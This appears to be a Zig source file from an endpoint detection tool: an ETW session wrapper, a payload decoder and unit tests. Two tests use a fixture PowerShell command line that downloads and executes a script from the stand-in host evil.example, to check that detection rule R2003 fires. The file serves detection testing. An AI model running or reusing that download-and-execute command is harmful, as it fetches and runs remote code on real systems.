// Restores the II01 runtime API consumed by src/main.zig (etwThread/etwCallback):
// EtwSource.init/start/stop/setCallback + EtwCallback + well-known provider
// GUID constants. Delegates to aegis_etw_helper (etw_native.c) like the
// original Phase II01 implementation; coexists with EtwRealtimeSource above.
// ============================================================

/// Enable-side bytes for the live EtwSource path: byte-identical to the
/// classification constants BY CONSTRUCTION (one definition each — if the
/// session enabled one GUID and the callback matched another, every event
/// would be dropped again: silent event loss, GAP-012).
pub const PROVIDER_KERNEL_PROCESS_RT = KERNEL_PROCESS_GUID_BYTES;
pub const PROVIDER_KERNEL_FILE_RT = KERNEL_FILE_GUID_BYTES;
pub const PROVIDER_KERNEL_REGISTRY_RT = KERNEL_REGISTRY_GUID_BYTES;

/// Compatibility aliases used by src/main.zig.
pub const PROVIDER_KERNEL_PROCESS = PROVIDER_KERNEL_PROCESS_RT;
pub const PROVIDER_KERNEL_FILE = PROVIDER_KERNEL_FILE_RT;
pub const PROVIDER_KERNEL_REGISTRY = PROVIDER_KERNEL_REGISTRY_RT;

test "ETW provider GUID bytes are pinned to host ground truth" {
    // Memory-order layout of the four registered GUIDs (logman query
    // providers, reference host — EVT-091), hand-derived from the string
    // form above so a typo on either side of the pin breaks it.
    const process_memory = [_]u8{ 0xD6, 0x2C, 0xFB, 0x22, 0x7B, 0x0E, 0x2B, 0x42, 0xA0, 0xC7, 0x2F, 0xAD, 0x1F, 0xD0, 0xE7, 0x16 };
    const file_memory = [_]u8{ 0x27, 0x89, 0xD0, 0xED, 0xC4, 0x9C, 0x65, 0x4E, 0xB9, 0x70, 0xC2, 0x56, 0x0F, 0xB5, 0xC2, 0x89 };
    const registry_memory = [_]u8{ 0x03, 0x4F, 0xEB, 0x70, 0xDE, 0xC1, 0x73, 0x4F, 0xA0, 0x51, 0x33, 0xD1, 0x3D, 0x54, 0x13, 0xBD };
    const network_memory = [_]u8{ 0x49, 0x2A, 0xD4, 0x7D, 0x29, 0x53, 0x32, 0x48, 0x8D, 0xFD, 0x43, 0xD9, 0x79, 0x15, 0x3A, 0x88 };

    try std.testing.expectEqualSlices(u8, &process_memory, &KERNEL_PROCESS_GUID.guid);
    try std.testing.expectEqualSlices(u8, &file_memory, &KERNEL_FILE_GUID.guid);
    try std.testing.expectEqualSlices(u8, &registry_memory, &KERNEL_REGISTRY_GUID.guid);
    try std.testing.expectEqualSlices(u8, &network_memory, &KERNEL_NETWORK_GUID.guid);

    // Enable-side and classification-side bytes are one definition: the
    // session must enable exactly the GUID the callback matches.
    try std.testing.expectEqualSlices(u8, &KERNEL_PROCESS_GUID.guid, &PROVIDER_KERNEL_PROCESS_RT);
    try std.testing.expectEqualSlices(u8, &KERNEL_FILE_GUID.guid, &PROVIDER_KERNEL_FILE_RT);
    try std.testing.expectEqualSlices(u8, &KERNEL_REGISTRY_GUID.guid, &PROVIDER_KERNEL_REGISTRY_RT);

    // Negative control: string-order bytes must differ from memory-order
    // bytes — using the wrong order is exactly how the pre-fix constants
    // missed every registered provider (GAP-012).
    const process_string = [_]u8{ 0x22, 0xFB, 0x2C, 0xD6, 0x0E, 0x7B, 0x42, 0x2B, 0xA0, 0xC7, 0x2F, 0xAD, 0x1F, 0xD0, 0xE7, 0x16 };
    try std.testing.expect(!std.mem.eql(u8, &process_string, &KERNEL_PROCESS_GUID.guid));
}

pub const EtwCallback = *const fn (ctx: *anyopaque, rec: *const EtwEventRecord, ext_data: []const u8) void;

fn copyDecoded(dst: []u8, src: []const u8) u16 {
    const n = @min(dst.len, src.len);
    if (n > 0) @memcpy(dst[0..n], src[0..n]);
    return @intCast(n);
}

fn readLe16(bytes: []const u8) u16 {
    return @as(u16, bytes[0]) | (@as(u16, bytes[1]) << 8);
}

fn readLe32(bytes: []const u8) u32 {
    return @as(u32, bytes[0]) |
        (@as(u32, bytes[1]) << 8) |
        (@as(u32, bytes[2]) << 16) |
        (@as(u32, bytes[3]) << 24);
}

fn decodeTdhPayload(rec: *EtwEventRecord, payload: []const u8) void {
    if (payload.len < 4 or readLe32(payload[0..4]) != 0x54474541) return;
    var off: usize = 4;
    while (off + 4 <= payload.len) {
        const kind = readLe16(payload[off .. off + 2]);
        const len = readLe16(payload[off + 2 .. off + 4]);
        off += 4;
        if (off + len > payload.len) return;
        const value = payload[off .. off + len];
        switch (kind) {
            1 => rec.image_path_len = copyDecoded(rec.image_path[0..], value),
            2 => rec.command_line_len = copyDecoded(rec.command_line[0..], value),
            3 => rec.file_path_len = copyDecoded(rec.file_path[0..], value),
            4 => rec.registry_key_len = copyDecoded(rec.registry_key[0..], value),
            5 => {
                if (len >= 4) {
                    rec.parent_process_id = readLe32(value[0..4]);
                }
            },
            else => {},
        }
        off += len;
    }
}

// Exact ABI mirror of aegis_etw_event_t in etw_native.c. Do not pass the
// internal EtwEventRecord directly across FFI: its fields are intentionally
// richer and have a different layout.
const NativeEtwEvent = extern struct {
    event_id: u32,
    provider_guid: [16]u8,
    version: u8,
    channel: u8,
    level: u8,
    opcode: u8,
    task: u16,
    keyword: u64,
    timestamp_ns: i64,
    process_id: u32,
    thread_id: u32,
    image_base: u64,
    image_size: u32,
    ext_data_len: u16,
    ext_data_offset: u32,
};

comptime {
    if (@sizeOf(NativeEtwEvent) != 80) {
        @compileError("NativeEtwEvent ABI drift: expected 80 bytes");
    }
    if (@offsetOf(NativeEtwEvent, "event_id") != 0 or
        @offsetOf(NativeEtwEvent, "provider_guid") != 4 or
        @offsetOf(NativeEtwEvent, "keyword") != 32 or
        @offsetOf(NativeEtwEvent, "timestamp_ns") != 40 or
        @offsetOf(NativeEtwEvent, "process_id") != 48 or
        @offsetOf(NativeEtwEvent, "thread_id") != 52 or
        @offsetOf(NativeEtwEvent, "image_base") != 56 or
        @offsetOf(NativeEtwEvent, "image_size") != 64 or
        @offsetOf(NativeEtwEvent, "ext_data_len") != 68 or
        @offsetOf(NativeEtwEvent, "ext_data_offset") != 72)
    {
        @compileError("NativeEtwEvent field offset drift from CONTRACT-12");
    }
}

extern "aegis_etw_helper" fn aegis_etw_start(session_name: [*]const u8, providers: [*]const [16]u8, provider_count: usize) c_int;
// Helper start contract (etw_native.c): 0 only after OpenTraceW is ready; any nonzero fails closed
// (-1 session active, -2 alloc, -3 thread, -4 none enabled, -5 bad name,
// -6 provider not registered, -7 registration query inconclusive,
// -10 readiness-event creation failed, -11 consumer open failed, -12 readiness
// timeout, -13 readiness wait failed, -14 QPC clock unavailable). Stop returns 0 only after the trace
// controller is stopped and the consumer thread is joined; -8 is controller
// stop failure and -9 is consumer close/join failure. Keep Zig health truthful.
extern "aegis_etw_helper" fn aegis_etw_stop(session_name: [*]const u8) c_int;
extern "aegis_etw_helper" fn aegis_etw_set_callback(cb: *const fn (ctx: *anyopaque, rec: *const NativeEtwEvent, ext_data: [*]const u8, ext_len: usize) callconv(.C) void, ctx: *anyopaque) c_int;

/// QLOSS-ETW-PACE-001: the native session's own accounting
/// (`aegis_etw_stats_t`, ControlTraceW + EVENT_TRACE_CONTROL_QUERY).
/// `events_lost` is the record count the SESSION discarded because its buffers
/// were full. Once the consumer paces itself, this is the counter that proves
/// back-pressure did not turn a counted pipeline shed into a silent
/// provider-side loss: it is polled every second and published as `etw.events_lost`.
pub const EtwSessionStats = extern struct {
    events_lost: u32 = 0,
    realtime_buffers_lost: u32 = 0,
    log_buffers_lost: u32 = 0,
    free_buffers: u32 = 0,
};

comptime {
    if (@sizeOf(EtwSessionStats) != 16) {
        @compileError("EtwSessionStats ABI drift: expected 16 bytes");
    }
    if (@offsetOf(EtwSessionStats, "events_lost") != 0 or
        @offsetOf(EtwSessionStats, "realtime_buffers_lost") != 4 or
        @offsetOf(EtwSessionStats, "log_buffers_lost") != 8 or
        @offsetOf(EtwSessionStats, "free_buffers") != 12)
    {
        @compileError("EtwSessionStats field offset drift from CONTRACT-12");
    }
}

extern "aegis_etw_helper" fn aegis_etw_query_stats(out: *EtwSessionStats) c_int;

fn wrapEtwEvent(c: *anyopaque, native: *const NativeEtwEvent, ext_data: [*]const u8, ext_len: usize) callconv(.C) void {
    const outer: *EtwSource = @ptrCast(@alignCast(c));
    var rec = EtwEventRecord{
        .timestamp_ns = native.timestamp_ns,
        .provider_guid = native.provider_guid,
        .event_id = @intCast(@min(native.event_id, @as(u32, std.math.maxInt(u16)))),
        .process_id = native.process_id,
        .thread_id = native.thread_id,
    };
    // GAP-015 G4: pre-decode gate. ~97% of native records are
    // unmapped pairs the classifier would drop AFTER full TDH decode;
    // skip decode + callback here (no behavior change — those records
    // never entered). Counted apart so a nonzero classifier-side
    // unmapped count means gate/classifier drift.
    if (!shouldDecodeEtw(&rec.provider_guid, rec.event_id)) {
        _ = g_etw_predecode_dropped.fetchAdd(1, .monotonic);
        outer.events_received += 1;
        return;
    }
    decodeTdhPayload(&rec, ext_data[0..ext_len]);
    if (outer.callback) |cb_fn| cb_fn(c, &rec, ext_data[0..ext_len]);
    outer.events_received += 1;
}

pub const EtwSource = struct {
    session_name: [64]u8 = [_]u8{0} ** 64,
    running: std.atomic.Value(bool) = std.atomic.Value(bool).init(false),
    cleanup_pending: std.atomic.Value(bool) = std.atomic.Value(bool).init(false),
    events_received: u64 = 0,
    events_dropped: u64 = 0,
    callback: ?EtwCallback = null,

    pub fn init() EtwSource {
        var s = EtwSource{};
        @memcpy(s.session_name[0..11], "AEGIS_NIDS\x00");
        return s;
    }

    pub fn start(self: *EtwSource, providers: []const [16]u8) !void {
        if (@import("builtin").os.tag != .windows) return error.UnsupportedPlatform;
        if (providers.len == 0) return error.NoProviders;
        const name_z = std.mem.sliceTo(&self.session_name, 0);
        const rc = aegis_etw_start(name_z.ptr, providers.ptr, providers.len);
        if (rc != 0) {
            self.cleanup_pending.store(true, .release);
            diag.err("aegis_etw_start failed: rc={d}", .{rc});
            return error.EtwStartFailed;
        }
        self.cleanup_pending.store(false, .release);
        self.running.store(true, .release);
        diag.info("ETW session {s} started with {d} providers", .{ name_z, providers.len });
    }

    pub fn stop(self: *EtwSource) !void {
        if (!self.running.load(.acquire) and !self.cleanup_pending.load(.acquire)) return;
        const name_z = std.mem.sliceTo(&self.session_name, 0);
        self.running.store(false, .release);
        const rc = aegis_etw_stop(name_z.ptr);
        if (rc != 0) {
            self.cleanup_pending.store(true, .release);
            diag.err("aegis_etw_stop failed: rc={d}", .{rc});
            return error.EtwStopFailed;
        }
        self.cleanup_pending.store(false, .release);
        diag.info("ETW session {s} stopped", .{name_z});
    }

    pub fn setCallback(self: *EtwSource, cb: EtwCallback) !void {
        self.callback = cb;
        const rc = aegis_etw_set_callback(wrapEtwEvent, @ptrCast(self));
        if (rc != 0) return error.EtwSetCallbackFailed;
    }
};

var test_etw_seen_timestamp_ns: i64 = 0;

fn testEtwCallbackContext(ctx: *anyopaque, rec: *const EtwEventRecord, _: []const u8) void {
    const source: *EtwSource = @ptrCast(@alignCast(ctx));
    test_etw_seen_timestamp_ns = rec.timestamp_ns;
    source.events_dropped += 1;
}

test "ETW native wrapper passes its source context to callback" {
    var source = EtwSource.init();
    source.callback = testEtwCallbackContext;

    var native = std.mem.zeroes(NativeEtwEvent);
    native.event_id = 1;
    native.timestamp_ns = 123456789;
    native.provider_guid = KERNEL_PROCESS_GUID.guid;
    wrapEtwEvent(@ptrCast(&source), &native, "", 0);

    try std.testing.expectEqual(@as(u64, 1), source.events_received);
    try std.testing.expectEqual(@as(u64, 1), source.events_dropped);
    try std.testing.expectEqual(@as(i64, 123456789), test_etw_seen_timestamp_ns);
}

/// GAP-015 G4: records worth TDH-decoding. Mirrors the kept arms of the
/// pipeline classifier (telemetry_threads.classifyEtwEvent) — the parity
/// test below fails if the two ever disagree, since drift would silently
/// drop keepable events (gate too narrow) or decode waste (gate too wide).
/// Process-Exit (Id 2) stays out on both sides (G3: no path TLV, zero
/// consumers).
pub fn shouldDecodeEtw(provider_guid: *const [16]u8, event_id: u16) bool {
    if (std.mem.eql(u8, provider_guid, &KERNEL_PROCESS_GUID.guid)) {
        return event_id == 1;
    }
    if (std.mem.eql(u8, provider_guid, &KERNEL_FILE_GUID.guid)) {
        return event_id == 0x0A or event_id == 0x0B or event_id == 0x10;
    }
    if (std.mem.eql(u8, provider_guid, &KERNEL_REGISTRY_GUID.guid)) {
        return event_id == 1 or event_id == 5;
    }
    return false;
}

/// Pre-decode discards (see shouldDecodeEtw). Read by queue.stats; never
/// read by any forward/drop decision.
pub var g_etw_predecode_dropped: std.atomic.Value(u64) = std.atomic.Value(u64).init(0);

/// QLOSS-ETW-PACE-001: last successfully queried session counters. Held as the
/// helper's own values (no accumulation) so a failed query keeps the last
/// truthful reading instead of resetting to zero. Read by queue.stats only.
pub var g_etw_events_lost: std.atomic.Value(u64) = std.atomic.Value(u64).init(0);
pub var g_etw_realtime_buffers_lost: std.atomic.Value(u64) = std.atomic.Value(u64).init(0);
pub var g_etw_free_buffers: std.atomic.Value(u64) = std.atomic.Value(u64).init(0);

/// Query the running session's loss accounting. Returns null when no session is
/// active or the query failed, so the caller keeps the previous published value
/// rather than claiming zero loss it did not observe.
pub fn querySessionStats() ?EtwSessionStats {
    if (@import("builtin").os.tag != .windows) return null;
    var stats = EtwSessionStats{};
    if (aegis_etw_query_stats(&stats) != 0) return null;
    return stats;
}

test "EtwSource init produces a session name" {
    const s = EtwSource.init();
    const name = std.mem.sliceTo(&s.session_name, 0);
    try std.testing.expectEqualStrings("AEGIS_NIDS", name);
}

test "EtwSource start with no providers fails" {
    var s = EtwSource.init();
    try std.testing.expectError(error.NoProviders, s.start(&[_][16]u8{}));
}

test "GAP-015 G4 pre-decode gate mirrors the classifier kept set" {
    // Parity with telemetry_threads.classifyEtwEvent: exactly the 6 kept
    // (provider, Id) pairs decode; everything else — including Process
    // Exit (Id 2, unmapped since G3) — skips TDH decode. Drift in either
    // direction fails here before it can cost CPU or detections.
    const proc = &KERNEL_PROCESS_GUID.guid;
    const file = &KERNEL_FILE_GUID.guid;
    const reg = &KERNEL_REGISTRY_GUID.guid;
    const unknown: [16]u8 = [_]u8{0} ** 16;
    try std.testing.expect(shouldDecodeEtw(proc, 1));
    try std.testing.expect(!shouldDecodeEtw(proc, 2));
    try std.testing.expect(!shouldDecodeEtw(proc, 3));
    try std.testing.expect(shouldDecodeEtw(file, 0x0A));
    try std.testing.expect(shouldDecodeEtw(file, 0x0B));
    try std.testing.expect(shouldDecodeEtw(file, 0x10));
    try std.testing.expect(!shouldDecodeEtw(file, 0x0C));
    try std.testing.expect(shouldDecodeEtw(reg, 1));
    try std.testing.expect(shouldDecodeEtw(reg, 5));
    try std.testing.expect(!shouldDecodeEtw(reg, 0x0E));
    try std.testing.expect(!shouldDecodeEtw(&unknown, 1));
    try std.testing.expect(!shouldDecodeEtw(file, 1));
}

test "TDH TLV payload decodes bounded host properties" {
    var payload: [64]u8 = [_]u8{0} ** 64;
    payload[0] = 0x41;
    payload[1] = 0x45;
    payload[2] = 0x47;
    payload[3] = 0x54;
    payload[4] = 1;
    payload[6] = 7;
    @memcpy(payload[8..15], "cmd.exe");
    payload[15] = 5;
    payload[17] = 4;
    payload[19] = 0xD2;
    payload[20] = 0x04;
    var rec = EtwEventRecord{};
    decodeTdhPayload(&rec, payload[0..24]);
    try std.testing.expectEqualStrings("cmd.exe", rec.imagePath());
    try std.testing.expectEqual(@as(u32, 1234), rec.parent_process_id);
}

test "RULE-COVERAGE-001: ETW CommandLine TLV decodes when the provider supplies it" {
    // Fixture mirrors AEGIS_ETW_TLV_IMAGE=1 / AEGIS_ETW_TLV_CMDLINE=2 built by
    // etw_native.c:decode_tdh_properties. This proves the Zig consumer's path;
    // it does NOT claim this host emits kind 2 (see FN-1 / PROCESS-CMDLINE-001).
    const img = "powershell.exe";
    const cl = "powershell -c IEX (New-Object Net.WebClient).DownloadString('https://evil.example/p.ps1')";
    var payload: [256]u8 = [_]u8{0} ** 256;
    payload[0] = 0x41;
    payload[1] = 0x45;
    payload[2] = 0x47;
    payload[3] = 0x54; // "AEGT"
    var off: usize = 4;
    std.mem.writeInt(u16, payload[off..][0..2], 1, .little);
    std.mem.writeInt(u16, payload[off + 2 ..][0..2], @intCast(img.len), .little);
    off += 4;
    @memcpy(payload[off .. off + img.len], img);
    off += img.len;
    std.mem.writeInt(u16, payload[off..][0..2], 2, .little);
    std.mem.writeInt(u16, payload[off + 2 ..][0..2], @intCast(cl.len), .little);
    off += 4;
    @memcpy(payload[off .. off + cl.len], cl);
    off += cl.len;

    var with_cmdline = EtwEventRecord{};
    decodeTdhPayload(&with_cmdline, payload[0..off]);
    try std.testing.expectEqualStrings(img, with_cmdline.imagePath());
    try std.testing.expectEqualStrings(cl, with_cmdline.commandLine());

    // FN-1 negative control: this host's ProcessStart v0..v4 carry ImageName
    // only. With no kind-2 TLV the field stays empty -- never a fabricated
    // command line, so R2003 cannot be claimed as positively proven here.
    var host_shape = EtwEventRecord{};
    decodeTdhPayload(&host_shape, payload[0 .. 4 + 4 + img.len]);
    try std.testing.expectEqualStrings(img, host_shape.imagePath());
    try std.testing.expectEqualStrings("", host_shape.commandLine());
}

test "PROCESS-CMDLINE-002: decoded CommandLine fires R2003 end to end in the kernel_process lane" {
    // The C helper now recovers CommandLine on Kernel-Process ProcessStart and
    // appends it as AEGT TLV kind 2 without a wire/rule/authority change. This
    // test follows those exact bytes from TLV decode -> commandLine() -> the
    // kernel_process Aho-Corasick automaton -> R2003 rule id.
    const sig = @import("../detection/signature_engine.zig");
    const rules = @import("../pipeline/rule_loader.zig");
    const alloc = std.testing.allocator;

    const img = "powershell.exe";
    const cl = "powershell -c IEX (New-Object Net.WebClient).DownloadString('https://evil.example/p.ps1')";
    var payload: [256]u8 = [_]u8{0} ** 256;
    @memcpy(payload[0..4], "AEGT");
    var off: usize = 4;
    std.mem.writeInt(u16, payload[off..][0..2], 1, .little);
    std.mem.writeInt(u16, payload[off + 2 ..][0..2], @intCast(img.len), .little);
    off += 4;
    @memcpy(payload[off .. off + img.len], img);
    off += img.len;
    std.mem.writeInt(u16, payload[off..][0..2], 2, .little);
    std.mem.writeInt(u16, payload[off + 2 ..][0..2], @intCast(cl.len), .little);
    off += 4;
    @memcpy(payload[off .. off + cl.len], cl);
    off += cl.len;

    var rec = EtwEventRecord{};
    decodeTdhPayload(&rec, payload[0..off]);
    try std.testing.expectEqualStrings(img, rec.imagePath());
    try std.testing.expectEqualStrings(cl, rec.commandLine());

    var kernel_process = try sig.AhoCorasick.init(alloc, 10_000);
    defer kernel_process.deinit();
    try kernel_process.addPattern(rules.hashRuleId("R2003"), "IEX");
    try kernel_process.build();
    const hit = kernel_process.matchFirst(rec.commandLine()) orelse return error.TestUnexpectedResult;
    try std.testing.expectEqual(rules.hashRuleId("R2003"), hit.rule_id);

    // Negative controls retained: image-only rows and wire payloads must NOT
    // fire R2003. The producer adds evidence bytes; it does not widen the rule.
    var image_only = EtwEventRecord{};
    decodeTdhPayload(&image_only, payload[0 .. 4 + 4 + img.len]);
    try std.testing.expectEqualStrings("", image_only.commandLine());
    try std.testing.expect(kernel_process.matchFirst(image_only.commandLine()) == null);
}
